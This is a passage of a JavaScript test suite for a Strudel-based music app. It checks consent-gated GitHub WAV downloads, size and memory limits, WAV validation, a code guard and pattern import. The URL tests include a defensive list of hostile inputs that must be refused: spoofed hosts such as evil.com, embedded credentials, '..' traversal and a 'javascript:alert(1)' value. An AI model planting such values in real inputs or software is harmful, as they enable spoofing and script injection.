      const resp = (bytes, chunk = 400, lenHeader = true) => ({ ok: true, status: 200, headers: { get: (k) => (lenHeader && k.toLowerCase() === 'content-length' ? String(bytes.length) : null) }, body: { getReader: () => { let i = 0; return { read: async () => (i >= bytes.length ? { done: true } : { done: false, value: bytes.subarray(i, (i += chunk)) }) }; } } });
      const mkStore = () => { const m = {}; return { getItem: (k) => m[k] ?? null, setItem: (k, v) => { m[k] = String(v); }, m }; };
      const deferred = () => { let res; const p = new Promise((r) => { res = r; }); return { p, res }; };
      const mk = (o = {}) => { const calls = { fetch: [], register: [], unregister: [] }; const mgr = createSourceManager({ storage: o.storage || mkStore(), limits: { ...MANAGER_LIMITS, ...(o.limits || {}) },
        fetch: o.fetch || (async (url, init) => { calls.fetch.push([url, init]); return resp(wav()); }), decode: o.decode || (async (buf) => ({ bytes: 1000 })), register: async (name, d, c) => { calls.register.push([name, c]); }, unregister: (n) => calls.unregister.push(n), rate: o.rate }); return { mgr, calls }; };
      const tick = () => new Promise((r) => setTimeout(r, 5));
      // consent
      { const { mgr, calls } = mk(); const a = await mgr.request(pinned);
        check('Sample Source manager: an arriving spec is new and nothing is fetched', a.state === 'new' && /Allow github\.com\/o\/r/.test(a.why) && calls.fetch.length === 0);
        const o = await mgr.request(pinned, { origin: 'own' }); const [url, init] = calls.fetch[0] || [];
        check('Sample Source manager: a spec the person adds loads, with redirect error, no credentials, no referrer, and the address the parser built', o.state === 'ready' && url === `https://raw.githubusercontent.com/o/r/${SHA}/k.wav` && init.redirect === 'error' && init.credentials === 'omit' && init.referrerPolicy === 'no-referrer' && calls.register[0][0] === await sampleName(pinned));
        check('Sample Source manager: an invalid spec never fetches', (await mgr.request('github:o/r@../x/k.wav', { origin: 'own' })).state === 'error' && calls.fetch.length === 1); }
      { const st = mkStore(); { const { mgr } = mk({ storage: st }); await mgr.request(pinned, { origin: 'own' }); await mgr.request(branch, { origin: 'own' }); }
        const { mgr, calls } = mk({ storage: st }); const again = await mgr.request(pinned), other = await mgr.request(pinned2), br = await mgr.request(branch);
        check('Sample Source manager: this browser\'s own earlier approval of the exact commit loads on arrival; a different commit and a branch ask again, and a branch is never remembered', again.state === 'ready' && other.state === 'new' && br.state === 'new' && calls.fetch.length === 1 && !st.m['pb.sampleapproved'].includes('@main/'));
        const d = mgr.decline(pinned); const { mgr: m3, calls: c3 } = mk({ storage: st }); const after = await m3.request(pinned);
        check('Sample Source manager: declining forgets the approval and unregisters the sound', d.state === 'declined' && calls.unregister.length === 1 && after.state === 'new' && c3.fetch.length === 0);
        const bad = mkStore(); bad.setItem('pb.sampleapproved', JSON.stringify([branch, 'github:x/../y@main/a.wav', pinned2])); const { mgr: m4, calls: c4 } = mk({ storage: bad });
        check('Sample Source manager: a stored list is re-checked (a branch or hostile entry in it gives nothing)', (await m4.request(branch)).state === 'new' && (await m4.request(pinned2)).state === 'ready' && c4.fetch.length === 1); }
      // limits
      { const big = new Uint8Array(3000); big.set(wav(100)); const { mgr, calls } = mk({ limits: { bytes: 1000 }, fetch: async () => resp(big, 700, false) }); const r = await mgr.request(pinned, { origin: 'own' });
        check('Sample Source manager: with no length header the bytes are counted as they arrive and the file is refused past the cap, leaving nothing registered and the counter back at zero', r.state === 'error' && /larger/.test(r.why) && calls.register.length === 0 && mgr.stats().boardBytes === 0); }
      { const { mgr, calls } = mk({ limits: { boardBytes: 1000 }, fetch: async () => resp(wav(700), 200) }); const [a, b] = await Promise.all([mgr.request(pinned, { origin: 'own' }), mgr.request(pinned2, { origin: 'own' })]);
        const states = [a.state, b.state].sort().join();
        check('Sample Source manager: two parallel downloads share one byte counter (the second is refused once the board is full)', states === 'error,ready' && mgr.stats().boardBytes === 744 && calls.register.length === 1); }
      { const { mgr } = mk({ fetch: async () => resp(new Uint8Array(900).fill(7), 300) }); const r = await mgr.request(pinned, { origin: 'own' });
        check('Sample Source manager: a file that is not a WAV is refused by the header check before any decode', r.state === 'error' && /cannot be used/.test(r.why)); }
      { const specs = Array.from({ length: 6 }, (_, i) => `github:o/r@${String(i).repeat(40)}/k.wav`); const { mgr } = mk(); const rs = []; for (const sp of specs) rs.push((await mgr.request(sp, { origin: 'own' })).state);
        check('Sample Source manager: a board can hold at most 4 downloaded sounds [' + rs.join() + ']', rs.filter((x) => x === 'ready').length === 4 && rs.filter((x) => x === 'error').length === 2); }
      { const specs = Array.from({ length: 3 }, (_, i) => `github:o/r@${String(i + 3).repeat(40)}/k.wav`); let live = 0; const { mgr } = mk({ decode: async () => { live++; await tick(); live--; return { bytes: 1000 }; } });
        await Promise.all(specs.map((sp) => mgr.request(sp, { origin: 'own' })));
        check('Sample Source manager: three parallel loads decode one at a time', mgr.stats().maxDecoding === 1 && live === 0); }
      { const { mgr, calls } = mk({ limits: { residentBytes: 60000 }, decode: async () => ({ bytes: 38400 }) }); await mgr.request(pinned, { origin: 'own' }); await mgr.request(pinned2, { origin: 'own' });
        check('Sample Source manager: the resident decoded-audio budget evicts the least recently used sound (unregistered, loadable again)', mgr.status(pinned).state === 'new' && mgr.status(pinned2).state === 'ready' && calls.unregister.length === 1 && mgr.stats().residentBytes <= 60000); }
      // 0015 F1-F3: the whole container is judged, the real decoder rate sets the memory bound, a reversed copy is paid for from the same budget
      { const { wavPreflight } = await import('../src/samplesource.js');
        const chunk = (id, body) => { const b = new Uint8Array(8 + body.length + (body.length & 1)), dv = new DataView(b.buffer); [...id].forEach((c, i) => { b[i] = c.charCodeAt(0); }); dv.setUint32(4, body.length, true); b.set(body, 8); return b; };
        const fmtBody = (ch, rate, bits) => { const b = new Uint8Array(16), dv = new DataView(b.buffer), ba = ch * bits / 8; dv.setUint16(0, 1, true); dv.setUint16(2, ch, true); dv.setUint32(4, rate, true); dv.setUint32(8, rate * ba, true); dv.setUint16(12, ba, true); dv.setUint16(14, bits, true); return b; };
        const riff = (...parts) => { const n = parts.reduce((a, c) => a + c.length, 4), b = new Uint8Array(8 + n), dv = new DataView(b.buffer); [...'RIFF'].forEach((c, i) => { b[i] = c.charCodeAt(0); }); dv.setUint32(4, n, true); [...'WAVE'].forEach((c, i) => { b[8 + i] = c.charCodeAt(0); }); let o = 12; for (const p of parts) { b.set(p, o); o += p.length; } return b; };
        const F = (ch = 1, rate = 8000, bits = 8) => chunk('fmt ', fmtBody(ch, rate, bits)), D = (n) => chunk('data', new Uint8Array(n)), L = chunk('LIST', new Uint8Array(10));
        check('WAV preflight (0015 F1): a second format chunk or a second audio chunk is refused (the 0.01 s then 90 s file), a plain file with a LIST chunk before and after the audio is fine', !wavPreflight(riff(F(), D(80), F(), D(720000))).ok && /more than one format/.test(wavPreflight(riff(F(), D(80), F(), D(80))).why) && /more than one audio/.test(wavPreflight(riff(F(), D(80), D(80))).why) && wavPreflight(riff(L, F(), L, D(800), L)).ok);
        check('WAV preflight (0015 F1): audio before the format, and a chunk that runs past the end of the file, are refused', /must come before/.test(wavPreflight(riff(D(80), F())).why) && /past the end/.test(wavPreflight((() => { const b = riff(F(), D(800)); const o = new Uint8Array(b.length + 8 + 4); o.set(b); [...'LIST'].forEach((c, i) => { o[b.length + i] = c.charCodeAt(0); }); new DataView(o.buffer).setUint32(b.length + 4, 1000, true); return o; })()).why));
        const forty = riff(F(2, 8000, 8), D(40 * 8000 * 2)), at = (rate) => wavPreflight(forty, { ...MANAGER_LIMITS, contextRate: rate });
        check('WAV preflight (0015 F2): a 40 s stereo file needs 15 MB at a 48 kHz decoder and 61 MB at 192 kHz, so only the first passes the 30 MB cap [' + at(48000).decodedBytes + ']', at(48000).ok && at(48000).decodedBytes === 15360000 && !at(192000).ok && /memory/.test(at(192000).why));
        { let decodes = 0; const { mgr } = mk({ rate: () => 192000, fetch: async () => resp(forty, 400000), decode: async () => { decodes++; return { bytes: 1000 }; } }); const r = await mgr.request(pinned, { origin: 'own' });
          check('Sample Source manager (0015 F2): with a 192 kHz decoder the same file is refused before any decode starts', r.state === 'error' && /memory/.test(r.why) && decodes === 0);
          const ok = mk({ rate: () => 48000, fetch: async () => resp(forty, 400000), decode: async () => ({ bytes: 15360000, seconds: 40 }) }); const r2 = await ok.mgr.request(pinned, { origin: 'own' });
          check('Sample Source manager (0015 F2): at 48 kHz it loads, and the memory counted is what the decoder reports', r2.state === 'ready' && ok.mgr.stats().residentBytes === 15360000); }
        { const { mgr, calls } = mk({ decode: async () => ({ bytes: 40 * 1024 * 1024, seconds: 10 }) }); const r = await mgr.request(pinned, { origin: 'own' });
          check('Sample Source manager (0015 F1 backstop): a decoder that returns more audio than a sound may use is refused and nothing is registered', r.state === 'error' && /decoded to more/.test(r.why) && calls.register.length === 0); }
        { const { mgr, calls } = mk({ limits: { residentBytes: 50000 }, decode: async () => ({ bytes: 38400 }) }); await mgr.request(pinned, { origin: 'own' });
          let before = null; const second = mk({ limits: { residentBytes: 50000 } });   // a second manager proves nothing; the real check is below
          const { mgr: m2, calls: c2 } = mk({ limits: { residentBytes: 50000 }, decode: async () => { before = m2.stats().residentBytes; return { bytes: 38400 }; } });
          await m2.request(pinned, { origin: 'own' }); const hold = before; await m2.request(pinned2, { origin: 'own' });
          check('Sample Source manager (0015 F3): room is made BEFORE a decode, so the sound that is released is gone while the new one decodes (resident never above the cap) [' + before + ']', m2.status(pinned).state === 'new' && m2.status(pinned2).state === 'ready' && before === 0 && hold === 0 && m2.stats().residentBytes <= 50000 && mgr.stats().residentBytes <= 50000 && second); }
        { const { mgr } = mk({ limits: { residentBytes: 100000 }, decode: async () => ({ bytes: 38400 }) }); await mgr.request(pinned, { origin: 'own' }); await mgr.request(pinned2, { origin: 'own' });
          const nA = await sampleName(pinned), nB = await sampleName(pinned2), before = mgr.stats().residentBytes, ok = mgr.reserveExtra(nA, 38400);
          check('Sample Source manager (0015 F3): a reversed copy is paid for from the same budget: another sound is released to make room, the copy counts, and a second ask for the same sound is free', ok === true && mgr.status(pinned).state === 'ready' && mgr.status(pinned2).state === 'new' && mgr.stats().residentBytes === 76800 && before === 76800 && mgr.reserveExtra(nA, 38400) === true && mgr.stats().residentBytes === 76800 && nB);
          const lone = mk({ limits: { residentBytes: 50000 }, decode: async () => ({ bytes: 38400 }) }); await lone.mgr.request(pinned, { origin: 'own' });
          check('Sample Source manager (0015 F3): a lone sound with no room for its reversed copy is told no, and nothing is counted or released', lone.mgr.reserveExtra(await sampleName(pinned), 38400) === false && lone.mgr.stats().residentBytes === 38400 && lone.mgr.status(pinned).state === 'ready' && lone.mgr.reserveExtra('pbsrc_' + '0'.repeat(64), 1) === false);
          await mgr.request(pinned, { origin: 'decline' }).catch(() => {}); }
      }
      // 0018 F5: the room for a second file is judged only after the first one is registered and counted, so two queued decodes never hold more than the cap at once
      { let C = null, decodes = 0, peak = 0, first = true; const gate = deferred();
        const made = mk({ limits: { residentBytes: 50000 }, decode: async () => { decodes++; const live = decodes * 38400 - C.calls.unregister.length * 38400; peak = Math.max(peak, live); if (first) { first = false; await gate.p; } return { bytes: 38400 }; } }); C = made;
        const pa = made.mgr.request(pinned, { origin: 'own' }); await tick(); const pb = made.mgr.request(pinned2, { origin: 'own' }); await tick(); gate.res(); await Promise.all([pa, pb]);
        check('Sample Source manager (0018 F5): two queued decodes under a 50,000-byte cap never have more than 50,000 bytes alive at once (the first is released before the second is decoded) [peak ' + peak + ']', peak <= 50000 && decodes === 2 && made.mgr.status(pinned).state === 'new' && made.mgr.status(pinned2).state === 'ready' && made.mgr.stats().residentBytes === 38400 && made.mgr.stats().maxDecoding === 1); }
      // cancellation
      { const gate = deferred(); const { mgr, calls } = mk({ fetch: async () => { await gate.p; return resp(wav()); } }); const pending = mgr.request(pinned, { origin: 'own' }); await tick(); mgr.decline(pinned); gate.res(); await pending; await tick();
        check('Sample Source manager: declining before the download ends leaves nothing registered and nothing counted', calls.register.length === 0 && mgr.status(pinned).state === 'declined' && mgr.stats().boardBytes === 0); }
      { const gate = deferred(); const { mgr, calls } = mk({ decode: async () => { await gate.p; return { bytes: 1000 }; } }); const pending = mgr.request(pinned, { origin: 'own' }); await tick(); await tick(); mgr.release(pinned); gate.res(); await pending; await tick();
        check('Sample Source manager: switching the board while a decode runs drops the late result (nothing registered, back to new)', calls.register.length === 0 && mgr.status(pinned).state === 'new' && mgr.stats().names.length === 0); }
      { const { mgr } = mk({ fetch: async () => { throw new TypeError('network down'); } }); const r = await mgr.request(pinned, { origin: 'own' });
        check('Sample Source manager: a network error gives a plain message and no sound', r.state === 'error' && /Could not download/.test(r.why)); }
      { const events = []; const { mgr } = mk(); const un = mgr.subscribe(() => events.push(mgr.status(pinned).state)); await mgr.request(pinned, { origin: 'own' }); mgr.decline(pinned); un(); await mgr.request(pinned2, { origin: 'own' });
        check('Sample Source manager: a listener hears each change (loading, ready, declined) until it unsubscribes [' + events.join() + ']', events.join() === 'loading,ready,declined'); } }
    // Sample Source, step 5: the module. The code holds only the generated name; the address never appears in it; a bad address is emptied by the board check
    { const { sha256Hex, sampleNameSync, parseSampleSpec } = await import('../src/samplesource.js'), { cleanGraph } = await import('../src/validate.js'), { guardCode } = await import('../src/guard.js');
      const hex = async (t) => [...new Uint8Array(await crypto.subtle.digest('SHA-256', new TextEncoder().encode(t)))].map((b) => b.toString(16).padStart(2, '0')).join('');
      const lens = [0, 1, 3, 54, 55, 56, 57, 63, 64, 65, 119, 120, 128, 300], bad = []; for (const n of lens) { const t = 'abé中'.repeat(Math.ceil(n / 4)).slice(0, n); if (sha256Hex(t) !== await hex(t)) bad.push(n); }
      check('the synchronous SHA-256 matches the browser\'s own on strings at every padding boundary' + (bad.length ? ' [differs at ' + bad + ']' : ''), bad.length === 0);
      const spec = `github:o/r@${'c'.repeat(40)}/sounds/k.wav`, g = eg(), src = mn('samplesource', 0, 0, { src: spec }), out = mn('output', 0, 0, {}); g.nodes.push(src, out);
      g.wires.push({ id: 'w1', from: { node: src.id, port: 'out' }, to: { node: out.id, port: 'in' } }); normalize(g);
      const c = compile(g), name = sampleNameSync(spec);
      check('Sample Source: what the app runs is s("pbsrc_<64 hex>") and never contains the address, the owner or the commit; the code shown (and opened in strudel.cc) names the file the way Strudel does, samples({ k: [sounds/k.wav] }, github:o/r/<commit>) and s("k"), with no hashed name', c.run.includes(`s("${name}")`) && !/github|raw\.|o\/r|cccccccc|samples\(/.test(c.run) && /^pbsrc_[0-9a-f]{64}$/.test(name) && c.issues.length === 0
        && c.code.includes("samples({ k: ['sounds/k.wav'] }, 'github:o/r/" + 'c'.repeat(40) + "')") && c.code.includes('s("k")') && !/pbsrc_/.test(c.code));
      check('Sample Source: what the app runs passes the safety check with no new allowed call, and the portable text with its samples() line is refused (so it can only ever be shown, copied and opened in strudel.cc, never run here)', guardCode(c.run) === null && guardCode(c.code) !== null);
      const knob = mn('samplesource', 0, 0, { src: spec, speed: 2, begin: 0.25, end: 0.5, gain: 0.8 }), g2 = eg(); g2.nodes.push(knob, mn('output', 0, 0, {})); g2.wires.push({ id: 'w', from: { node: knob.id, port: 'out' }, to: { node: g2.nodes[1].id, port: 'in' } }); normalize(g2);
      const c2 = compile(g2).code; check('Sample Source writes speed, begin, end and gain like a Sample does', /\.speed\(2\)/.test(c2) && /\.begin\(0\.25\)/.test(c2) && /\.end\(0\.5\)/.test(c2) && /\.gain\(0\.8\)/.test(c2));
      { const fg = eg(), fs = mn('samplesource', 0, 0, { src: spec, fit: 'on' }); fg.nodes.push(fs, mn('output', 0, 0, {})); fg.wires.push({ id: 'w', from: { node: fs.id, port: 'out' }, to: { node: fg.nodes[1].id, port: 'in' } }); normalize(fg);
        const fc = compile(fg); check('Sample Source with fit on writes .fit() (runs and shows), and off writes none', /\.fit\(\)/.test(fc.code) && /\.fit\(\)/.test(fc.run) && guardCode(fc.run) === null && !/\.fit\(\)/.test(c2));
        const { flipSource } = await import('../src/sourceswitch.js'); flipSource(fs, 'bank'); check('fit carries over when a Source is switched from GitHub file to Bank', fs.type === 'sample' && fs.params.fit === 'on'); }
      const badG = eg(), bn = mn('samplesource', 0, 0, { src: 'github:a/b@../c/main/k.wav' }); badG.nodes.push(bn, mn('output', 0, 0, {})); badG.wires.push({ id: 'w', from: { node: bn.id, port: 'out' }, to: { node: badG.nodes[1].id, port: 'in' } }); normalize(badG);
      const cb = compile(badG); check('Sample Source with a hostile address writes nothing and says why', !/pbsrc_/.test(cb.code) && cb.issues.some((i) => /Sample Source/.test(i.msg)));
      const cleaned = cleanGraph({ v: 1, nodes: [{ id: 'a', type: 'samplesource', x: 0, y: 0, params: { src: 'github:a/b@../c/main/k.wav', allowed: true } }, { id: 'b', type: 'samplesource', x: 0, y: 0, params: { src: spec, allowed: true } }], wires: [] }), nodes = (cleaned.graph || cleaned).nodes;
      check('the board check empties an address the parser refuses, keeps a good one, and drops any "allowed" field (permission is never read from a board)', nodes.find((n) => n.id === 'a').params.src === '' && nodes.find((n) => n.id === 'b').params.src === spec && nodes.every((n) => !('allowed' in n.params))); }
    // Sample Source: a pasted web address becomes the one reference the parser accepts (or is refused with a reason)
    { const { specFromUrl } = await import('../src/samplesource.js'), C = 'b'.repeat(40), want = `github:o/r@${C}/s/k.wav`;
      const good = [`https://github.com/o/r/blob/${C}/s/k.wav`, `https://github.com/o/r/blob/${C}/s/k.wav?raw=true`, `https://github.com/o/r/raw/${C}/s/k.wav`, `https://raw.githubusercontent.com/o/r/${C}/s/k.wav`, want, ` ${want} `];
      const hostile = ['https://evil.com/o/r/blob/main/k.wav', 'http://github.com/o/r/blob/main/k.wav', 'https://github.com/o/r/blob/main/k.wav?x=1', 'https://github.com/o/r/blob/main/k.wav#a', 'https://user:pw@github.com/o/r/blob/main/k.wav', 'https://github.com:8443/o/r/blob/main/k.wav',
        'https://github.com/o/r/tree/main/s', 'https://github.com/o/r/blob/main/s/k.mp3', 'https://github.com/o/r/blob/main/../k.wav', 'https://github.com/o/r/blob/main/s/k%20x.wav', 'https://raw.githubusercontent.com/o/r/main/k.wav?token=1', 'https://github.com.evil.com/o/r/blob/main/k.wav', 'not an address', '', 'javascript:alert(1)', 'https://github.com/o/r'];
      const okAll = good.every((x) => specFromUrl(x).ok && specFromUrl(x).spec === want), bad = hostile.filter((x) => specFromUrl(x).ok);
      check('a pasted GitHub page or raw link becomes the github: reference; ' + hostile.length + ' hostile or unusable addresses are refused' + (bad.length ? ' [accepted: ' + bad.join(' | ') + ']' : ''), okAll && bad.length === 0); }
    { const { specFromUrl, parseSampleSpec } = await import('../src/samplesource.js');   // the address box: the link as typed in a real report ("github:switchangel/breaks/blob/main/10_break.wav") is read as the file link it is; the stored form stays strict
      const L = specFromUrl('github:switchangel/breaks/blob/main/10_break.wav'), L2 = specFromUrl('github:o/r/raw/main/s/k.wav'), pack = specFromUrl('github:o/r/main'), amb = specFromUrl('github:o/r/blob/main/k.mp3'), dots = specFromUrl('github:o/r/blob/../k.wav'), both = specFromUrl('github:o/r@main/blob/x/k.wav');
      check('the address box turns github:OWNER/REPO/blob/REF/PATH into github:OWNER/REPO@REF/PATH (blob and raw), refuses a pack, an mp3 and a .. part, and the parser itself stays strict ' + JSON.stringify([L.spec, L2.spec, pack.ok, amb.ok, dots.ok]),
        L.ok && L.spec === 'github:switchangel/breaks@main/10_break.wav' && L2.ok && L2.spec === 'github:o/r@main/s/k.wav' && !pack.ok && !amb.ok && !dots.ok && !parseSampleSpec('github:switchangel/breaks/blob/main/10_break.wav').ok && both.ok === parseSampleSpec('github:o/r@main/blob/x/k.wav').ok); }
    // Sample picture: waveform peaks and a spectrogram worked out from plain numbers
    { const { peaksOf, spectrogramOf, monoOf, pictureOf, FMIN } = await import('../src/audiopic.js'), sr = 44100, n = sr * 2, x = new Float32Array(n);
      for (let i = sr; i < n; i++) x[i] = 0.5 * Math.sin((2 * Math.PI * 1000 * i) / sr);   // silence for one second, then a 1 kHz tone
      x[Math.floor(sr * 0.25)] = 1;   // and one click in the silent half
      const pk = peaksOf(x, 100);
      check('waveform peaks: loud only where the sound is (columns of the silent half are 0 except the click, the tone half reaches 0.5)', pk[12 * 2 + 1] === 1 && pk[10 * 2 + 1] === 0 && Math.abs(pk[75 * 2 + 1] - 0.5) < 0.01 && pk[75 * 2] < -0.49 && pk.length === 200);
      const H = 72, sp = spectrogramOf(x, sr, 100, H), rowOf = (hz) => Math.round((1 - Math.log(hz / FMIN) / Math.log(12000 / FMIN)) * H - 0.5);
      const col = (c) => Array.from({ length: H }, (_, r) => sp[r * 100 + c]), best = (c) => col(c).indexOf(Math.max(...col(c)));
      check('spectrogram: the 1 kHz tone is brightest near its own row (' + best(75) + ' vs ' + rowOf(1000) + '), the silent half is black, and a click is bright across the pitches', Math.abs(best(75) - rowOf(1000)) <= 2 && Math.max(...col(10)) === 0 && col(12).filter((v) => v > 30).length > H * 0.8 && sp.length === 100 * H);
      const pic = pictureOf({ numberOfChannels: 2, length: n, sampleRate: sr, getChannelData: (c) => (c ? x.map((v) => -v) : x) }, 64, 20, 30);
      check('a stereo file with opposite channels mixes to silence (the picture shows what a mono listener hears)', Math.max(...pic.wave.map(Math.abs)) === 0 && pic.seconds === 2 && pic.spec.length === 64 * 30); }
    // Slice module: the importer turns slice() and splice() into it, compile writes them back, and the events match real Strudel (lines taken from real shared songs)
    { const { importStrudel } = await import('../src/importer.js'), lines = [
        '$: s("bev").splice(8, "[0 1 2 3 4 5 6 7]")',
        '$: s("bev").slice(16, "[[0,0] 1 2 3 4 5 [6,6] [3,3] 8 9 10 [11 <0 11>] 12 13 14 15]/4").clip(1)',
        '$: s("bev*2").splice(8, "[1 1 <2!2 [[2, 2] [2]] 2!3> 3 4 5 6 <7!5 [1 2]>]").gain(.8)',
        '$: s("bev").slice(4, "0 2 ~ 3")',
        '$: s("bev").struct("x ~ x x").slice(4, "0 2 1 3")'];
      const rows = [];
      for (const src of lines) { const r = importStrudel(src), code = compile(r.graph).code, types = r.graph.nodes.map((n) => n.type);
        const a = await evs(src, 8), b = await evs(code, 8); rows.push({ src: src.slice(4, 40), slice: types.includes('slice'), skipped: r.report.skipped.length, same: JSON.stringify(a) === JSON.stringify(b) && a.length > 0, n: a.length }); }
      check('slice() and splice() from real songs become a Slice module and play the same events over 8 cycles ' + JSON.stringify(rows.map((r) => [r.slice, r.same, r.n])), rows.every((r) => r.slice && r.same && r.skipped === 0));
      const keep = ['$: s("bev").slice(4, "0 2 1 3").begin(.2)', '$: s("bev").slice(4, note("0 1"))', '$: s("bev").slice(40, "0 1")', '$: s("bev").slice(4, "a b")', '$: note("c3 e3").slice(4, "0 1")'];
      const kept = keep.map((src) => { const r = importStrudel(src); return r.graph.nodes.some((n) => n.type === 'slice'); });
      check('slice() with a start next to it, a non-text order, 40 parts, letters as the order, or notes stays as written code [' + kept.join() + ']', kept.every((k) => !k));
      const g = eg(), sm = mn('sample', 0, 0, { name: 'bev' }), sl = mn('slice', 0, 0, { n: 4, order: '0 2 1 3', mode: 'splice' }), o = mn('output', 0, 0, {}); g.nodes.push(sm, sl, o);
      g.wires.push({ id: 'a', from: { node: sm.id, port: 'out' }, to: { node: sl.id, port: 'in' } }, { id: 'b', from: { node: sl.id, port: 'out' }, to: { node: o.id, port: 'in' } }); normalize(g);
      const cc = compile(g); const { guardCode } = await import('../src/guard.js');
      check('a Slice module writes .splice(4, "0 2 1 3") after the sample and passes the safety check', /\.splice\(4, "0 2 1 3"\)/.test(cc.code) && guardCode(cc.code) === null && cc.issues.length === 0);
      sl.params.order = 'a"b'; const bad = compile(g); check('a Slice with an order that is not numbers plays the sound uncut and says why', !/\.slice|\.splice/.test(bad.code) && bad.issues.some((i) => /Slice/.test(i.msg))); }
    // Slice orders written as a polymeter, {a b c}%n (6 of the 69 shared songs that slice used one): they become the module too, play the same events, and the guard counts the steps %n makes
    { const { importStrudel } = await import('../src/importer.js'), { guardCode } = await import('../src/guard.js'), rows = [];
      for (const src of ['$: s("bev").slice(8, "{0 4 2}%8")', '$: s("bev").splice(8, "{0 1 2 3 4}%8")', '$: s("bev*2").slice(8, "<{0 4 2}%8 [1 2]>")', '$: s("bev").slice(16, "{0 4 2 6 [1 3]}%16").clip(1)']) {
        const r = importStrudel(src), code = compile(r.graph).code, a = await evs(src, 8), b = await evs(code, 8);
        rows.push({ src: src.slice(4, 44), slice: r.graph.nodes.some((n) => n.type === 'slice'), skipped: r.report.skipped.length, same: JSON.stringify(a) === JSON.stringify(b) && a.length > 0, n: a.length }); }
      check('Slice orders written as {a b c}%n become a Slice module and play exactly the same events over 8 cycles ' + JSON.stringify(rows.map((r) => [r.slice, r.same, r.n])), rows.every((r) => r.slice && r.same && r.skipped === 0));
      check('Guard: {a b c}%n counts n steps, so %8 is allowed and %4000 is refused as too dense (it was counted as 3 either way)', guardCode('$: s("bev").slice(8, "{0 1 2}%8")') === null && /too dense/.test(guardCode('$: note("{c3 d3 e3}%4000").s("sine")') || '') && guardCode('$: note("{c3 d3 e3}%64").s("sine")') === null); }
    // Source: samples({name: ['file.wav']}, 'github:...') in real songs becomes Source modules (GitHub file side), and the Bank | GitHub file switch keeps everything
    { const { importStrudel } = await import('../src/importer.js'), { flipSource } = await import('../src/sourceswitch.js'), { cleanGraph } = await import('../src/validate.js'), { sampleNameSync, parseSampleSpec } = await import('../src/samplesource.js');
      const MAP = "samples({\n  thailand: ['Thailand.wav'],\n  brazil: ['Brazil.wav'],\n  ny: ['new_york.wav'],\n  sri: ['sri_lanka.wav']\n}, 'github:limabeanbronchitos/soundfiles')\n".replace('bronchitos', 'bronchitis');
      const real = ['$: s("thailand")\n  .slice(4, "0 1 2 3")\n  .gain(0.05)\n  .room(1.5)\n  .lpf(800)\n  .mask("<0!4 1!4>")',
        '$: stack(\n  s("ny").slice(4, "0 1 2 3").gain(0.3).room(1.5).crush(4),\n  s("ny").struct("1(2,8)").gain(0.3).room(1.5).crush(4)\n).mask("<0!32 1!4>")',
        '$: stack(\n  s("sri").slice(4, "0 1 2 3").gain(0.3).room(1.5),\n  s("sri").struct("1(3,8)").gain(0.3).room(1.5)\n).mask("<0!40 1!4>")'];
      const win = [[0, 8], [32, 36], [40, 44]], want = { thailand: 'Thailand.wav', ny: 'new_york.wav', sri: 'sri_lanka.wav' };
      const evsAt = async (c, a, b) => (await evaluate(c, false)).queryArc(a, b).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.toFraction()}-${h.whole.end.toFraction()} ${JSON.stringify(Object.entries(h.value).filter(([k]) => k !== 'color').sort())}`).sort().join('|');
      globalThis.samples = () => {};   // the original lines run in real Strudel; the sample map itself only loads sounds
      const rows = [];
      for (let i = 0; i < real.length; i++) {
        const r = importStrudel(MAP + '\n' + real[i]), name = Object.keys(want)[i], spec = 'github:limabeanbronchitis/soundfiles@main/' + want[name], types = r.graph.nodes.map((n) => n.type), code = compile(r.graph).run;
        const hash = sampleNameSync(spec), a = await evsAt(MAP + '\n' + real[i], ...win[i]), b = (await evsAt(code, ...win[i])).split(hash).join(name);
        rows.push({ name, sources: r.graph.nodes.filter((n) => n.type === 'samplesource' && n.params.src === spec).length, bank: types.includes('sample'), slice: types.includes('slice'), skipped: r.report.skipped.length, same: a === b && a.length > 0 });
      }
      delete globalThis.samples;
      check('real song lines with a samples({...}, github) map become Source modules for the named GitHub files (no Bank module left) and play the same events over the cycles where each is not masked ' + JSON.stringify(rows), rows.every((r) => r.sources >= 1 && !r.bank && r.slice && r.skipped === 0 && r.same));
      const r1 = importStrudel(MAP + '$: s("thailand")');
      check('the import note says the files become Sources, from the main branch which can change, and that nothing downloads until allowed, and no sound is reported as silent', r1.report.notes.some((t) => /become Source modules/.test(t) && /can change/.test(t) && /Nothing downloads/.test(t)) && !r1.report.notes.some((t) => /will be silent/.test(t)));
      const hostile = [["samples({bd: ['a.mp3']}, 'github:o/r')", 'bd'], ["samples({bd: ['a.wav', 'b.wav']}, 'github:o/r')", 'bd'], ["samples({bd: ['../x/y.wav']}, 'github:o/r')", 'bd'], ["samples({bd: ['a.wav']}, 'https://evil.example/')", 'bd'], ["samples({bd: ['a.wav']}, 'github:o/r/b?x=1')", 'bd'], ["samples({bd: [x]}, 'github:o/r')", 'bd']];
      const hres = hostile.map(([m, n]) => { const r = importStrudel(m + '\n$: s("' + n + '")'); return r.graph.nodes.some((x) => x.type === 'samplesource') ? 'SOURCE' : 'bank'; });
      check('a map with an mp3, two files for one name, a path with .., another host, a query in the branch, or a non-text file stays out of Sources [' + hres.join() + ']', hres.every((x) => x === 'bank'));
      const part = importStrudel(MAP + '$: s("thailand brazil")'), fit = importStrudel(MAP + '$: s("thailand").fit()');
      check('s("thailand brazil") (two names) stays a Bank pattern, and .fit() on a file Source stays as written code', part.graph.nodes.some((n) => n.type === 'sample') && !part.graph.nodes.some((n) => n.type === 'samplesource') && fit.graph.nodes.some((n) => n.type === 'code' && /\.fit\(\)/.test(n.params.code)));
      // the switch
      const sw = { id: 'n1', type: 'sample', params: { name: 'bd*2 [hh sd]', bank: 'RolandTR909', gain: 0.4, speed: 2, lpf: 900, fit: 'on' } };
      flipSource(sw, 'file'); const toFile = { type: sw.type, src: sw.params.src, gain: sw.params.gain, speed: sw.params.speed, lpf: sw.params.lpf, alt: { ...sw.alt } };
      sw.params.src = 'github:o/r@main/kick.wav'; flipSource(sw, 'bank'); const back = { type: sw.type, name: sw.params.name, bank: sw.params.bank, fit: sw.params.fit, gain: sw.params.gain, alt: { ...sw.alt } };
      flipSource(sw, 'file'); const again = { type: sw.type, src: sw.params.src };
      check('the Source switch: Bank to GitHub file keeps gain, speed and filter and remembers the bank text; back restores the text, bank and fit; the file typed meanwhile comes back too ' + JSON.stringify([toFile, back, again]),
